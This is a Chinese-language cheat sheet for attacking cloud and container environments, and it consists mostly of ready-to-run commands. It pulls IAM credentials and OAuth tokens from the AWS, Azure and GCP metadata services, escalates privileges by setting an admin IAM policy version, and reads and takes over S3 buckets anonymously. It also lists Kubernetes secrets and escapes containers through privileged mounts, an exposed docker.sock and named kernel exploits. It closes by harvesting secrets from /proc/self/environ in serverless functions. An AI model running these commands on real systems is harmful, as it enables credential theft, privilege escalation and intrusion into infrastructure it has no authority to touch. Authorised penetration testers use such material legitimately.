## 云与容器

命中信号：云账号、IAM、元数据服务、对象存储、K8s、容器逃逸、Serverless。

### 元数据服务

```bash
# AWS
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME
# IMDSv2 要 token
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/
# Azure / GCP
curl -s -H Metadata:true "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
curl -s -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
```

### IAM 提权

```bash
aws sts get-caller-identity
aws iam list-attached-user-policies --user-name USER
aws iam list-user-policies --user-name USER
# 已知可提权的常见组合：iam:CreatePolicyVersion、iam:PassRole + lambda:CreateFunction、iam:AttachUserPolicy
aws iam create-policy-version --policy-arn ARN --policy-document file://admin.json --set-as-default
```

### 对象存储接管

```bash
aws s3 ls s3://BUCKET --no-sign-request
aws s3 cp s3://BUCKET/KEY - --no-sign-request
aws s3api get-bucket-acl --bucket BUCKET --no-sign-request
# 找可写到站点根的同名桶
```

### K8s

```bash
kubectl auth can-i --list
kubectl get secrets -A
kubectl get pods -A -o wide
# 逃逸面：hostPath 挂载、privileged、hostPID、hostNetwork
kubectl get pod POD -o yaml | grep -E "hostPath|privileged|hostPID|hostNetwork"
```

### 容器逃逸

```bash
# 特权容器
capsh --print | grep sys_admin && mount /dev/sda1 /mnt
# cgroup v1 release_agent
# docker.sock 暴露
ls -l /var/run/docker.sock && docker -H unix:///var/run/docker.sock ps
# 内核漏洞：CVE-2022-0847 dirtypipe、CVE-2021-3493 overlayfs
```

### Serverless

环境变量里找凭据、读 `/proc/self/environ`、利用冷启动复用做横向。
